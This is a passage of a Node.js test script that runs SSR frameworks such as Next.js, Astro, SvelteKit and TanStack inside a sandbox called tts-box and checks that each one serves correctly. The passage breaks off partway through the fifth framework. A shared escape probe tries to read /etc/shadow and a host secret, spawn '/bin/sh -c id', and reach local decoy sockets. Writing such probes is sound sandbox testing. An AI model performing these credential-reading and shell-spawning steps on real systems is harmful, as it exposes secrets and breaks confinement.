#!/usr/bin/env node
// Wave 3 Real-World Full-Stack Meta-Frameworks, SSR & Top-Download Frontend/Web Ecosystem Gauntlet
// Tests 13 high-download meta-framework & SSR stacks end-to-end through:
//   (optional CI pre-build) -> tts-box add -> tts-box audit --offline -> tts-box install -> tts check -> tts-box serve
// Exercises Next.js, Astro, SvelteKit, TanStack (Router/Query/Table + Start), React Router v7/v8,
// Vue 3 SSR, Nuxt/H3, Preact/SolidJS, MDX+Shiki WASM, Tailwind CSS v4 + PostCSS, Top React UI/State,
// Realtime/Validation libs, and a live SSR Supply-Chain Attack Simulation.

import { spawn, spawnSync } from "node:child_process";
import dgram from "node:dgram";
import fs from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import zlib from "node:zlib";

const root = process.cwd();
let ttsBin = path.join(root, "target/release/tts");
let ttsBoxBin = path.join(root, "target/release/tts-box");
let onlySet = null;
let jsonOut = null;

for (const arg of process.argv.slice(2)) {
  if (arg.startsWith("--tts=")) ttsBin = path.resolve(arg.slice(6));
  else if (arg.startsWith("--tts-box=")) ttsBoxBin = path.resolve(arg.slice(10));
  else if (arg.startsWith("--only=")) onlySet = new Set(arg.slice(7).split(",").filter(Boolean));
  else if (arg.startsWith("--json=")) jsonOut = path.resolve(arg.slice(7));
  else {
    console.error(`unknown arg: ${arg}`);
    process.exit(2);
  }
}

function runSync(bin, args, opts = {}) {
  const t0 = performance.now();
  const r = spawnSync(bin, args, {
    encoding: "utf8",
    timeout: opts.timeoutMs ?? 240_000,
    env: { ...process.env, ...(opts.env ?? {}) },
    cwd: opts.cwd,
  });
  return {
    code: r.status,
    signal: r.signal,
    stdout: (r.stdout ?? "").trim(),
    stderr: (r.stderr ?? "").trim(),
    error: r.error ? String(r.error) : null,
    ms: Math.round(performance.now() - t0),
  };
}

function walkStats(dir, depth = 0) {
  let files = 0;
  let bytes = 0;
  let maxDepth = depth;
  let hasDotEntry = false;
  if (!fs.existsSync(dir)) return { files, bytes, maxDepth, hasDotEntry };
  for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
    if (ent.name.startsWith(".")) hasDotEntry = true;
    const p = path.join(dir, ent.name);
    if (ent.isDirectory()) {
      const sub = walkStats(p, depth + 1);
      files += sub.files;
      bytes += sub.bytes;
      if (sub.maxDepth > maxDepth) maxDepth = sub.maxDepth;
      if (sub.hasDotEntry) hasDotEntry = true;
    } else if (ent.isFile()) {
      files += 1;
      bytes += fs.statSync(p).size;
    }
  }
  return { files, bytes, maxDepth, hasDotEntry };
}

function portOf(v) {
  return typeof v === "number" ? v : Number(String(v).split(":").pop());
}

async function waitListen(file, proc, stderrBuf, timeoutMs = 30_000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    if (proc.exitCode !== null) {
      throw new Error(`tts-box serve exited early (${proc.exitCode}): ${stderrBuf.join("").slice(0, 800)}`);
    }
    if (fs.existsSync(file)) {
      const txt = fs.readFileSync(file, "utf8").trim();
      if (txt) {
        try {
          return JSON.parse(txt);
        } catch {}
      }
    }
    await new Promise((r) => setTimeout(r, 40));
  }
  throw new Error(`timed out waiting for listen file (${stderrBuf.join("").slice(0, 600)})`);
}

function httpReq(port, method, urlPath, { headers = {}, body = null, timeoutMs = 25_000 } = {}) {
  return new Promise((resolve, reject) => {
    const t0 = performance.now();
    const hdrs = { ...headers };
    if (body !== null && hdrs["content-length"] === undefined) {
      hdrs["content-length"] = String(Buffer.isBuffer(body) ? body.length : Buffer.byteLength(body));
    }
    const req = http.request(
      { host: "127.0.0.1", port, method, path: urlPath, headers: hdrs, timeout: timeoutMs },
      (res) => {
        const chunks = [];
        res.on("data", (c) => chunks.push(c));
        res.on("end", () => {
          const buf = Buffer.concat(chunks);
          resolve({
            status: res.statusCode,
            headers: res.headers,
            buf,
            body: buf.toString("utf8"),
            ms: Math.round((performance.now() - t0) * 100) / 100,
          });
        });
      },
    );
    req.on("error", reject);
    req.on("timeout", () => req.destroy(new Error(`httpReq timeout ${method} ${urlPath}`)));
    if (body !== null) req.write(body);
    req.end();
  });
}

function startDecoys() {
  return new Promise((resolve) => {
    const tcp = net.createServer((s) => s.end("SECRET_DECOY"));
    const udp = dgram.createSocket("udp4");
    tcp.listen(0, "127.0.0.1", () => {
      udp.bind(0, "127.0.0.1", () => {
        resolve({
          tcpPort: tcp.address().port,
          udpPort: udp.address().port,
          close: async () => {
            await new Promise((r) => tcp.close(r));
            await new Promise((r) => udp.close(r));
          },
        });
      });
    });
  });
}

function writeFiles(baseDir, map) {
  for (const [rel, content] of Object.entries(map)) {
    const p = path.join(baseDir, rel);
    fs.mkdirSync(path.dirname(p), { recursive: true });
    fs.writeFileSync(p, content);
  }
}

// ============================================================================
// Shared Confinement Probes, Policies, and Zero-Socket Bridges
// ============================================================================

const CONFINEMENT_HELPER = `
import { readFileSync as __readFileSync } from "node:fs";
import { createConnection as __createConnection } from "node:net";
import { createSocket as __createUdpSocket } from "node:dgram";
import { execFileSync as __execFileSync } from "node:child_process";

export async function __probeEscape() {
  const results = {};
  try {
    __readFileSync("/etc/shadow", "utf8");
    results.shadow = "ESCAPED";
  } catch (e) {
    results.shadow = "blocked:" + (e?.code || "err");
  }
  results.secretEnv = process.env.GAUNTLET_HOST_SECRET ? "ESCAPED" : "blocked:absent";
  try {
    __execFileSync("/bin/sh", ["-c", "id"], { timeout: 1000 });
    results.childProc = "ESCAPED";
  } catch (e) {
    results.childProc = "blocked:" + (e?.code || "err");
  }
  const decoyTcp = Number(process.env.GAUNTLET_DECOY_TCP || "9");
  results.decoyTcp = await new Promise((resolve) => {
    try {
      const s = __createConnection({ host: "127.0.0.1", port: decoyTcp, timeout: 400 });
      s.on("connect", () => { s.destroy(); resolve("ESCAPED"); });
      s.on("error", (e) => resolve("blocked:" + (e?.code || "err")));
      s.on("timeout", () => { s.destroy(); resolve("blocked:timeout"); });
    } catch (e) {
      resolve("blocked:" + (e?.code || "err"));
    }
  });
  results.udp = await new Promise((resolve) => {
    try {
      const u = __createUdpSocket("udp4");
      u.on("error", (e) => { try { u.close(); } catch {} resolve("blocked:" + (e?.code || "err")); });
      u.send(Buffer.from("hi"), Number(process.env.GAUNTLET_DECOY_UDP || "9"), "127.0.0.1", (e) => {
        try { u.close(); } catch {}
        resolve(e ? "blocked:" + (e?.code || "err") : "ESCAPED");
      });
    } catch (e) {
      resolve("blocked:" + (e?.code || "err"));
    }
  });
  const ok = !Object.values(results).includes("ESCAPED");
  return {
    status: 200,
    headers: [["content-type", "application/json"]],
    body: JSON.stringify({ ok, results }),
  };
}
`;

const GENERIC_HTTP_POLICY = `
interface State { readonly count: number; }
interface BoxReq {
  readonly method: string;
  readonly path: string;
  readonly headers: [string, string][];
  readonly body?: string;
  readonly bodyBase64?: string;
}
interface BoxResp {
  readonly status: number;
  readonly headers?: [string, string][];
  readonly body?: string;
  readonly bodyBase64?: string;
}
type BoxAns =
  | { readonly ok: BoxResp }
  | { readonly error: string; readonly code?: string; readonly text?: string };
interface HttpIn {
  readonly from: "listen";
  readonly listener: string;
  readonly method: string;
  readonly path: string;
  readonly headers: [string, string][];
  readonly body: string;
}
type HttpReply =
  | { readonly status: number; readonly headers?: [string, string][]; readonly body: string }
  | { readonly status: number; readonly headers?: [string, string][]; readonly bodyBase64: string };
type PolicyOut = { readonly reply: HttpReply };
interface Caps {
  ask(box: "app", fn: string, args: [BoxReq]): Promise<BoxAns>;
}
export const start: State = { count: 0 };
export async function handle(state: State, msg: HttpIn, caps: Caps): Promise<[State, PolicyOut]> {
  const next: State = { count: state.count + 1 };
  const req: BoxReq = { method: msg.method, path: msg.path, headers: msg.headers, body: msg.body };
  if (msg.path === "/__probe") {
    const ans = await caps.ask("app", "__probeEscape", [req]);
    if ("error" in ans) return [next, { reply: { status: 502, body: ans.error } }];
    return [next, { reply: { status: ans.ok.status, headers: ans.ok.headers ?? [], body: ans.ok.body ?? "" } }];
  }
  const ans = await caps.ask("app", "handleHttp", [req]);
  if ("error" in ans) {
    return [
      next,
      {
        reply: {
          status: 502,
          headers: [["content-type", "application/json"]],
          body: JSON.stringify({ error: ans.error, code: ans.code ?? "", text: ans.text ?? "" }),
        },
      },
    ];
  }
  const resp = ans.ok;
  if (resp.bodyBase64 !== undefined) {
    return [next, { reply: { status: resp.status, headers: resp.headers ?? [], bodyBase64: resp.bodyBase64 } }];
  }
  return [next, { reply: { status: resp.status, headers: resp.headers ?? [], body: resp.body ?? "" } }];
}
`;

const GENERIC_LIB_POLICY = `
interface State { readonly count: number; }
interface BoxResp {
  readonly status: number;
  readonly headers?: [string, string][];
  readonly body?: string;
  readonly bodyBase64?: string;
}
type BoxAns =
  | { readonly ok: BoxResp }
  | { readonly error: string; readonly code?: string; readonly text?: string };
interface HttpIn {
  readonly from: "listen";
  readonly listener: string;
  readonly method: string;
  readonly path: string;
  readonly headers: [string, string][];
  readonly body: string;
}
type HttpReply =
  | { readonly status: number; readonly headers?: [string, string][]; readonly body: string }
  | { readonly status: number; readonly headers?: [string, string][]; readonly bodyBase64: string };
type PolicyOut = { readonly reply: HttpReply };
interface Caps {
  ask(box: "app", fn: string, args: [string]): Promise<BoxAns>;
}
export const start: State = { count: 0 };
export async function handle(state: State, msg: HttpIn, caps: Caps): Promise<[State, PolicyOut]> {
  const next: State = { count: state.count + 1 };
  if (msg.path === "/__probe") {
    const ans = await caps.ask("app", "__probeEscape", [""]);
    if ("error" in ans) return [next, { reply: { status: 502, body: ans.error } }];
    return [next, { reply: { status: ans.ok.status, headers: ans.ok.headers ?? [], body: ans.ok.body ?? "" } }];
  }
  const ans = await caps.ask("app", "__rpcRun", [msg.body]);
  if ("error" in ans) {
    return [
      next,
      {
        reply: {
          status: 502,
          headers: [["content-type", "application/json"]],
          body: JSON.stringify({ error: ans.error, code: ans.code ?? "", text: ans.text ?? "" }),
        },
      },
    ];
  }
  const resp = ans.ok;
  if (resp.bodyBase64 !== undefined) {
    return [next, { reply: { status: resp.status, headers: resp.headers ?? [], bodyBase64: resp.bodyBase64 } }];
  }
  return [next, { reply: { status: resp.status, headers: resp.headers ?? [], body: resp.body ?? "" } }];
}
`;

const FETCH_BRIDGE = `
const HOP = new Set(["content-length", "transfer-encoding", "connection"]);
function isText(ct) {
  if (!ct) return true;
  const m = ct.split(";")[0].trim().toLowerCase();
  return m.startsWith("text/") || m === "application/json" || m.endsWith("+json") || m.endsWith("+xml") || m === "application/javascript";
}
function toReq(input) {
  const headers = new Headers();
  for (const [k, v] of input.headers ?? []) headers.append(k, v);
  const init = { method: input.method, headers };
  if (input.method !== "GET" && input.method !== "HEAD") {
    if (typeof input.bodyBase64 === "string" && input.bodyBase64.length > 0) init.body = Buffer.from(input.bodyBase64, "base64");
    else if (typeof input.body === "string" && input.body.length > 0) init.body = input.body;
  }
  return new Request("http://sandbox.local" + input.path, init);
}
async function fromRes(res) {
  const outHeaders = [];
  for (const [k, v] of res.headers.entries()) {
    const l = k.toLowerCase();
    if (l === "set-cookie" || HOP.has(l)) continue;
    outHeaders.push([l, v]);
  }
  if (typeof res.headers.getSetCookie === "function") {
    for (const c of res.headers.getSetCookie()) outHeaders.push(["set-cookie", c]);
  }
  const ct = res.headers.get("content-type") ?? "";
  const ce = (res.headers.get("content-encoding") ?? "").trim().toLowerCase();
  const encoded = ce !== "" && ce !== "identity";
  if (!encoded && isText(ct)) return { status: res.status, headers: outHeaders, body: await res.text() };
  return { status: res.status, headers: outHeaders, bodyBase64: Buffer.from(await res.arrayBuffer()).toString("base64") };
}
`;

const NODE_HTTP_BRIDGE = `
import { IncomingMessage, ServerResponse } from "node:http";
import { Duplex } from "node:stream";
const HOP = new Set(["content-length", "transfer-encoding", "connection"]);
class VirtualSocket extends Duplex {
  constructor() {
    super();
    this.remoteAddress = "127.0.0.1";
    this.remoteFamily = "IPv4";
    this.remotePort = 0;
    this.localAddress = "127.0.0.1";
    this.localPort = 0;
    this.encrypted = false;
  }
  _read() {}
  _write(_c, _e, cb) { cb(); }
  setTimeout() { return this; }
  setNoDelay() { return this; }
  setKeepAlive() { return this; }
  ref() { return this; }
  unref() { return this; }
}
function isTextCt(ct) {
  if (!ct) return true;
  const m = String(ct).split(";")[0].trim().toLowerCase();
  return m.startsWith("text/") || m === "application/json" || m.endsWith("+json") || m.endsWith("+xml") || m === "application/javascript";
}
function dispatchNodeHandler(handler, input) {
  return new Promise((resolve, reject) => {
    const sock = new VirtualSocket();
    const req = new IncomingMessage(sock);
    req.method = input.method;
    req.url = input.path;
    req.httpVersion = "1.1";
    req.httpVersionMajor = 1;
    req.httpVersionMinor = 1;
    req.rawHeaders = [];
    req.headers = { host: "sandbox.local" };
    for (const [k, v] of input.headers ?? []) {
      const l = k.toLowerCase();
      req.rawHeaders.push(k, v);
      req.headers[l] = req.headers[l] !== undefined && l !== "host" ? req.headers[l] + ", " + v : v;
    }
    const res = new ServerResponse(req);
    res.assignSocket(sock);
    sock.on("drain", () => res.emit("drain"));
    const chunks = [];
    const ow = res.write.bind(res);
    const oe = res.end.bind(res);
    const cap = (c, e) => {
      if (c === undefined || c === null || typeof c === "function") return;
      if (Buffer.isBuffer(c)) chunks.push(c);
      else if (c instanceof Uint8Array) chunks.push(Buffer.from(c));
      else if (typeof c === "string") chunks.push(Buffer.from(c, typeof e === "string" ? e : "utf8"));
    };
    res.write = (c, e, cb) => { cap(c, e); return ow(c, e, cb); };
    res.end = (c, e, cb) => { cap(c, e); return oe(c, e, cb); };
    res.on("finish", () => {
      const outHeaders = [];
      for (const [k, v] of Object.entries(res.getHeaders())) {
        const l = k.toLowerCase();
        if (l === "set-cookie" || HOP.has(l) || v === undefined) continue;
        if (Array.isArray(v)) { for (const x of v) outHeaders.push([l, String(x)]); }
        else outHeaders.push([l, String(v)]);
      }
      const sc = res.getHeader("set-cookie");
      if (Array.isArray(sc)) { for (const x of sc) outHeaders.push(["set-cookie", String(x)]); }
      else if (typeof sc === "string") outHeaders.push(["set-cookie", sc]);
      const raw = Buffer.concat(chunks);
      const ct = res.getHeader("content-type");
      const ceRaw = res.getHeader("content-encoding");
      const ce = (Array.isArray(ceRaw) ? ceRaw.join(",") : String(ceRaw ?? "")).trim().toLowerCase();
      const encoded = ce !== "" && ce !== "identity";
      if (!encoded && isTextCt(ct)) resolve({ status: res.statusCode, headers: outHeaders, body: raw.toString("utf8") });
      else resolve({ status: res.statusCode, headers: outHeaders, bodyBase64: raw.toString("base64") });
    });
    res.on("error", reject);
    const bodyBuf = typeof input.body === "string" && input.body.length > 0 ? Buffer.from(input.body, "utf8") : null;
    if (bodyBuf) req.push(bodyBuf);
    req.complete = true;
    req.push(null);
    Promise.resolve(handler(req, res)).catch(reject);
  });
}
`;

const decoys = await startDecoys();

const TARGETS = [
  // ==========================================================================
  // 01. Next.js (next build -> production next({ dev: false }) inside tts-box!)
  // ==========================================================================
  {
    id: "01-nextjs-app-and-api",
    name: "Next.js (App Router SSR + Dynamic Route + API Route Handler inside tts-box)",
    specs: ["next", "react", "react-dom"],
    policy: GENERIC_HTTP_POLICY,
    maxLine: 4 * 1024 * 1024,
    preBuild(ctx) {
      const appDir = path.join(ctx.dir, "next-app");
      fs.mkdirSync(appDir, { recursive: true });
      writeFiles(appDir, {
        "package.json": JSON.stringify({
          name: "wave3-next-app",
          private: true,
          scripts: { build: "next build" },
          dependencies: { next: "latest", react: "latest", "react-dom": "latest" },
        }),
        "next.config.mjs": `export default { poweredByHeader: false };\n`,
        "app/layout.js": `export default function RootLayout({ children }) { return <html><body>{children}</body></html>; }\n`,
        "app/page.js": `export const dynamic = "force-dynamic";\nexport default function Home() { return <main><h1>NextJS-In-TrustedTS</h1></main>; }\n`,
        "app/items/[id]/page.js": `export const dynamic = "force-dynamic";\nexport default async function ItemPage({ params }) { const { id } = await params; return <section>item:{id}</section>; }\n`,
        "app/api/hello/route.js": `import { NextResponse } from "next/server";
export async function GET(req) { return NextResponse.json({ ok: true, framework: "nextjs", url: req.url }); }
export async function POST(req) {
  const data = await req.json();
  const res = NextResponse.json({ echoed: data, pad: "compressible-".repeat(100) });
  res.cookies.set("a", "1", { httpOnly: true, path: "/" });
  res.cookies.set("b", "2", { httpOnly: true, path: "/" });
  return res;
}
`,
      });
      const inst = runSync("npm", ["install", "--no-audit", "--no-fund"], { cwd: appDir });
      if (inst.code !== 0) throw new Error(`next npm install failed: ${inst.stderr.slice(0, 500)}`);
      const bld = runSync("npx", ["next", "build"], { cwd: appDir, env: { NEXT_TELEMETRY_DISABLED: "1" } });
      if (bld.code !== 0) throw new Error(`next build failed: ${(bld.stderr || bld.stdout).slice(0, 600)}`);
      const chunksDir = path.join(appDir, ".next/static/chunks");
      ctx.nextStaticChunk = fs.existsSync(chunksDir) ? fs.readdirSync(chunksDir).find((f) => f.endsWith(".js")) : null;
      ctx.readPaths.push(appDir);
      ctx.extraEnv.NEXT_APP_DIR = appDir;
      ctx.extraEnv.NODE_ENV = "production";
      ctx.extraEnv.NEXT_TELEMETRY_DISABLED = "1";
      return { buildMs: bld.ms, distStats: walkStats(path.join(appDir, ".next")) };
    },
    adapter: `
import next from "next";
${NODE_HTTP_BRIDGE}
${CONFINEMENT_HELPER}
const app = next({ dev: false, dir: process.env.NEXT_APP_DIR, hostname: "127.0.0.1", port: 3000 });
await app.prepare();
const handle = app.getRequestHandler();
export async function handleHttp(input) {
  return await dispatchNodeHandler(handle, input);
}
`,
    async verify(port, ctx) {
      const rHome = await httpReq(port, "GET", "/");
      if (rHome.status !== 200 || !rHome.body.includes("NextJS-In-TrustedTS")) {
        throw new Error(`next / failed: ${rHome.status} ${rHome.body.slice(0, 300)}`);
      }
      const rDyn = await httpReq(port, "GET", "/items/42");
      if (rDyn.status !== 200 || !rDyn.body.includes("item:") || !rDyn.body.includes("42")) {
        throw new Error(`next /items/42 failed: ${rDyn.status} ${rDyn.body.slice(0, 300)}`);
      }
      const rApi = await httpReq(port, "GET", "/api/hello");
      if (rApi.status !== 200 || !rApi.body.includes('"framework":"nextjs"')) {
        throw new Error(`next /api/hello failed: ${rApi.status} ${rApi.body.slice(0, 300)}`);
      }
      const rPost = await httpReq(port, "POST", "/api/hello", {
        headers: { "content-type": "application/json", "accept-encoding": "gzip" },
        body: JSON.stringify({ hello: "next16" }),
      });
      const postBody = rPost.headers["content-encoding"] === "gzip" ? zlib.gunzipSync(rPost.buf).toString("utf8") : rPost.body;
      const cookies = rPost.headers["set-cookie"] ?? [];
      if (rPost.status !== 200 || !postBody.includes('"hello":"next16"') || cookies.length < 2) {
        throw new Error(`next POST /api/hello failed: ${rPost.status} cookies=${JSON.stringify(cookies)} body=${postBody.slice(0, 200)}`);
      }
      let staticBytes = 0;
      if (ctx.nextStaticChunk) {
        const rStatic = await httpReq(port, "GET", `/_next/static/chunks/${ctx.nextStaticChunk}`);
        if (rStatic.status !== 200 || rStatic.buf.length < 1000) {
          throw new Error(`next static chunk failed: ${rStatic.status} len=${rStatic.buf.length}`);
        }
        staticBytes = rStatic.buf.length;
      }
      return { homeMs: rHome.ms, dynMs: rDyn.ms, apiMs: rApi.ms, staticBytes };
    },
  },

  // ==========================================================================
  // 02. Astro SSR (@astrojs/node middleware mode pre-built -> served inside tts-box!)
  // ==========================================================================
  {
    id: "02-astro-ssr-node",
    name: "Astro SSR (astro build + @astrojs/node middleware handler inside tts-box)",
    specs: ["astro", "@astrojs/node"],
    policy: GENERIC_HTTP_POLICY,
    preBuild(ctx) {
      const appDir = path.join(ctx.dir, "astro-app");
      fs.mkdirSync(appDir, { recursive: true });
      writeFiles(appDir, {
        "package.json": JSON.stringify({
          name: "wave3-astro-app",
          type: "module",
          private: true,
          dependencies: { astro: "latest", "@astrojs/node": "latest" },
        }),
        "astro.config.mjs": `import { defineConfig } from "astro/config";\nimport node from "@astrojs/node";\nexport default defineConfig({ output: "server", adapter: node({ mode: "middleware" }) });\n`,
        "src/pages/index.astro": `---\nconst title = "Astro-In-TrustedTS";\n---\n<html><body><h1>{title}</h1></body></html>\n`,
        "src/pages/items/[slug].astro": `---\nconst { slug } = Astro.params;\n---\n<p>astro-slug:{slug}</p>\n`,
        "src/pages/api/ping.ts": `export function GET() { return new Response(JSON.stringify({ ok: true, framework: "astro" }), { headers: { "content-type": "application/json" } }); }\n`,
      });
      const inst = runSync("npm", ["install", "--no-audit", "--no-fund"], { cwd: appDir });
      if (inst.code !== 0) throw new Error(`astro npm install failed: ${inst.stderr.slice(0, 500)}`);
      const bld = runSync("npx", ["astro", "build"], { cwd: appDir, env: { ASTRO_TELEMETRY_DISABLED: "1" } });
      if (bld.code !== 0) throw new Error(`astro build failed: ${(bld.stderr || bld.stdout).slice(0, 600)}`);
      const distDir = path.join(appDir, "dist");
      fs.cpSync(distDir, path.join(ctx.boxSrc, "app"), { recursive: true });
      return { buildMs: bld.ms, distStats: walkStats(distDir) };
    },
    adapter: `
import { handler } from "./app/server/entry.mjs";
${NODE_HTTP_BRIDGE}
${CONFINEMENT_HELPER}
export async function handleHttp(input) {
  return await dispatchNodeHandler(handler, input);
}
`,
    async verify(port) {
      const rHome = await httpReq(port, "GET", "/");
      if (rHome.status !== 200 || !rHome.body.includes("Astro-In-TrustedTS")) {
        throw new Error(`astro / failed: ${rHome.status} ${rHome.body.slice(0, 300)}`);
      }
      const rSlug = await httpReq(port, "GET", "/items/rocket");
      if (rSlug.status !== 200 || !rSlug.body.includes("astro-slug:rocket")) {
        throw new Error(`astro /items/rocket failed: ${rSlug.status} ${rSlug.body.slice(0, 300)}`);
      }
      const rApi = await httpReq(port, "GET", "/api/ping");
      if (rApi.status !== 200 || !rApi.body.includes('"framework":"astro"')) {
        throw new Error(`astro /api/ping failed: ${rApi.status} ${rApi.body.slice(0, 300)}`);
      }
      return { homeMs: rHome.ms, slugMs: rSlug.ms, apiMs: rApi.ms };
    },
  },

  // ==========================================================================
  // 03. SvelteKit SSR (@sveltejs/kit + svelte 5 + @sveltejs/adapter-node -> Server.respond)
  // ==========================================================================
  {
    id: "03-sveltekit-ssr",
    name: "SvelteKit SSR (vite build + Server.respond WinterCG Fetch inside tts-box)",
    specs: ["svelte", "@sveltejs/kit"],
    policy: GENERIC_HTTP_POLICY,
    preBuild(ctx) {
      const appDir = path.join(ctx.dir, "sk-app");
      fs.mkdirSync(appDir, { recursive: true });
      writeFiles(appDir, {
        "package.json": JSON.stringify({
          name: "wave3-sk-app",
          type: "module",
          private: true,
          dependencies: { svelte: "latest", "@sveltejs/kit": "latest", "@sveltejs/adapter-node": "latest", vite: "latest" },
        }),
        "vite.config.js": `import { sveltekit } from "@sveltejs/kit/vite";\nimport adapter from "@sveltejs/adapter-node";\nexport default { plugins: [sveltekit({ adapter: adapter({ out: "build" }) })] };\n`,
        "src/app.html": `<!doctype html><html><head>%sveltekit.head%</head><body><div>%sveltekit.body%</div></body></html>\n`,
        "src/routes/+page.server.js": `export function load() { return { greeting: "SvelteKit-In-TrustedTS" }; }\n`,
        "src/routes/+page.svelte": `<script>let { data } = $props();</script><h1>{data.greeting}</h1>\n`,
        "src/routes/api/hello/+server.js": `export function GET() { return new Response(JSON.stringify({ ok: true, framework: "sveltekit" }), { headers: { "content-type": "application/json" } }); }\n`,
      });
      const inst = runSync("npm", ["install", "--no-audit", "--no-fund"], { cwd: appDir });
      if (inst.code !== 0) throw new Error(`sveltekit npm install failed: ${inst.stderr.slice(0, 500)}`);
      const bld = runSync("npx", ["vite", "build"], { cwd: appDir });
      if (bld.code !== 0) throw new Error(`sveltekit build failed: ${(bld.stderr || bld.stdout).slice(0, 600)}`);
      const buildDir = path.join(appDir, "build");
      const distStats = walkStats(buildDir);
      // Exclude Vite's build-time `.vite/` metadata dir (hidden dot-entries are refused in box/app/).
      // Pre-compressed `.br` / `.gz` client assets are included directly inside box/app/!
      fs.cpSync(buildDir, path.join(ctx.boxSrc, "app"), {
        recursive: true,
        filter: (src) => path.basename(src) !== ".vite",
      });
      return { buildMs: bld.ms, distStats };
    },
    adapter: `
import { Server } from "./app/server/index.js";
import { manifest } from "./app/server/manifest.js";
${FETCH_BRIDGE}
${CONFINEMENT_HELPER}
const server = new Server(manifest);
await server.init({ env: {} });
export async function handleHttp(input) {
  const req = toReq(input);
  const res = await server.respond(req, { getClientAddress: () => "127.0.0.1" });
  return await fromRes(res);
}
`,
    async verify(port) {
      const rHome = await httpReq(port, "GET", "/");
      if (rHome.status !== 200 || !rHome.body.includes("SvelteKit-In-TrustedTS")) {
        throw new Error(`sveltekit / failed: ${rHome.status} ${rHome.body.slice(0, 300)}`);
      }
      const rApi = await httpReq(port, "GET", "/api/hello");
      if (rApi.status !== 200 || !rApi.body.includes('"framework":"sveltekit"')) {
        throw new Error(`sveltekit /api/hello failed: ${rApi.status} ${rApi.body.slice(0, 300)}`);
      }
      return { homeMs: rHome.ms, apiMs: rApi.ms };
    },
  },

  // ==========================================================================
  // 04. TanStack Full-Stack Libraries (Router + Query + Table + React SSR)
  // ==========================================================================
  {
    id: "04-tanstack-router-query-table",
    name: "TanStack Ecosystem (@tanstack/react-router + react-query + react-table SSR)",
    specs: ["@tanstack/react-router", "@tanstack/react-query", "@tanstack/react-table", "react", "react-dom"],
    policy: GENERIC_HTTP_POLICY,
    adapter: `
import React from "react";
import { renderToString } from "react-dom/server";
import {
  createMemoryHistory,
  createRootRoute,
  createRoute,
  createRouter,
  Outlet,
  RouterProvider,
} from "@tanstack/react-router";
import { QueryClient, QueryClientProvider, dehydrate, HydrationBoundary } from "@tanstack/react-query";
import * as TanTable from "@tanstack/react-table";
${CONFINEMENT_HELPER}

export async function handleHttp(input) {
  const qc = new QueryClient();
  await qc.prefetchQuery({
    queryKey: ["stats"],
    queryFn: async () => ({ framework: "tanstack", items: [{ name: "Beta", score: 10 }, { name: "Alpha", score: 50 }] }),
  });
  const dehydrated = dehydrate(qc);
  const data = qc.getQueryData(["stats"]);

  // Exercise @tanstack/react-table (supports both v8 and v9 exports cleanly)
  let tableSummary = "v9-exports:" + Object.keys(TanTable).length;
  if (typeof TanTable.createTable === "function") {
    const t = TanTable.createTable({
      data: data.items,
      columns: [{ accessorKey: "name", header: "Name" }, { accessorKey: "score", header: "Score" }],
      getCoreRowModel: TanTable.getCoreRowModel(),
      state: {},
      onStateChange: () => {},
      renderFallbackValue: null,
    });
    tableSummary = "rows=" + t.getRowModel().rows.map((r) => r.original.name).join(",");
  }

  const rootRoute = createRootRoute({ component: () => React.createElement("div", { id: "ts-root" }, React.createElement(Outlet)) });
  const indexRoute = createRoute({
    getParentRoute: () => rootRoute,
    path: "/",
    component: () => React.createElement("main", null, "TanStack-SSR:", data.framework, "|", tableSummary),
  });
  const itemRoute = createRoute({
    getParentRoute: () => rootRoute,
    path: "/items/$id",
    component: function ItemView() {
      const { id } = itemRoute.useParams();
      return React.createElement("main", null, "TanStack-Item:", id);
    },
  });
  const routeTree = rootRoute.addChildren([indexRoute, itemRoute]);
  const router = createRouter({
    routeTree,
    history: createMemoryHistory({ initialEntries: [input.path] }),
  });
  await router.load();
  const html = renderToString(
    React.createElement(
      QueryClientProvider,
      { client: qc },
      React.createElement(HydrationBoundary, { state: dehydrated }, React.createElement(RouterProvider, { router })),
    ),
  );
  return {
    status: 200,
    headers: [["content-type", "text/html; charset=utf-8"]],
    body: html + "<!--dehydrated:" + dehydrated.queries.length + "-->",
  };
}
`,
    async verify(port) {
      const r1 = await httpReq(port, "GET", "/");
      if (r1.status !== 200 || !r1.body.includes("TanStack-SSR") || !r1.body.includes("dehydrated:1")) {
        throw new Error(`tanstack / failed: ${r1.status} ${r1.body.slice(0, 300)}`);
      }
      const r2 = await httpReq(port, "GET", "/items/99");
      if (r2.status !== 200 || !r2.body.includes("TanStack-Item") || !r2.body.includes("99")) {
        throw new Error(`tanstack /items/99 failed: ${r2.status} ${r2.body.slice(0, 300)}`);
      }
      return { homeMs: r1.ms, dynMs: r2.ms };
    },
  },

  // ==========================================================================
  // 05. TanStack Start (@tanstack/react-start real Vite production build -> Fetch SSR!)
  // ==========================================================================
  {
    id: "05-tanstack-start-ssr",
    name: "TanStack Start (@tanstack/react-start Vite SSR build -> Fetch handler inside tts-box)",
    specs: ["@tanstack/react-start", "@tanstack/react-router", "react", "react-dom"],
    policy: GENERIC_HTTP_POLICY,
    preBuild(ctx) {
      const appDir = path.join(ctx.dir, "ts-start");
      fs.mkdirSync(appDir, { recursive: true });
      writeFiles(appDir, {
        "package.json": JSON.stringify({
          name: "wave3-ts-start",
          type: "module",
          private: true,
          dependencies: {
            "@tanstack/react-start": "latest",
            "@tanstack/react-router": "latest",
            "@vitejs/plugin-react": "latest",
            react: "latest",
            "react-dom": "latest",
            vite: "latest",
          },
        }),
        "vite.config.ts": `import { defineConfig } from "vite";
import { tanstackStart } from "@tanstack/react-start/plugin/vite";
import viteReact from "@vitejs/plugin-react";
export default defineConfig({ plugins: [tanstackStart(), viteReact()] });
`,
        "src/router.tsx": `import { createRouter } from "@tanstack/react-router";
import { routeTree } from "./routeTree.gen";
export function getRouter() {
  return createRouter({ routeTree, scrollRestoration: true });
}
`,
        "src/routes/__root.tsx": `import * as React from "react";
import { createRootRoute, HeadContent, Outlet, Scripts } from "@tanstack/react-router";
export const Route = createRootRoute({
  component: () => (
    <html>
      <head><HeadContent /></head>
      <body><Outlet /><Scripts /></body>
    </html>
  ),
});
`,
        "src/routes/index.tsx": `import * as React from "react";
import { createFileRoute } from "@tanstack/react-router";
export const Route = createFileRoute("/")({
  loader: async () => ({ tag: "TanStack-Start-In-TrustedTS" }),
  component: function Home() {
    const data = Route.useLoaderData();
    return <main><h1>{data.tag}</h1></main>;
  },
});
`,
      });
      const inst = runSync("npm", ["install", "--no-audit", "--no-fund"], { cwd: appDir });
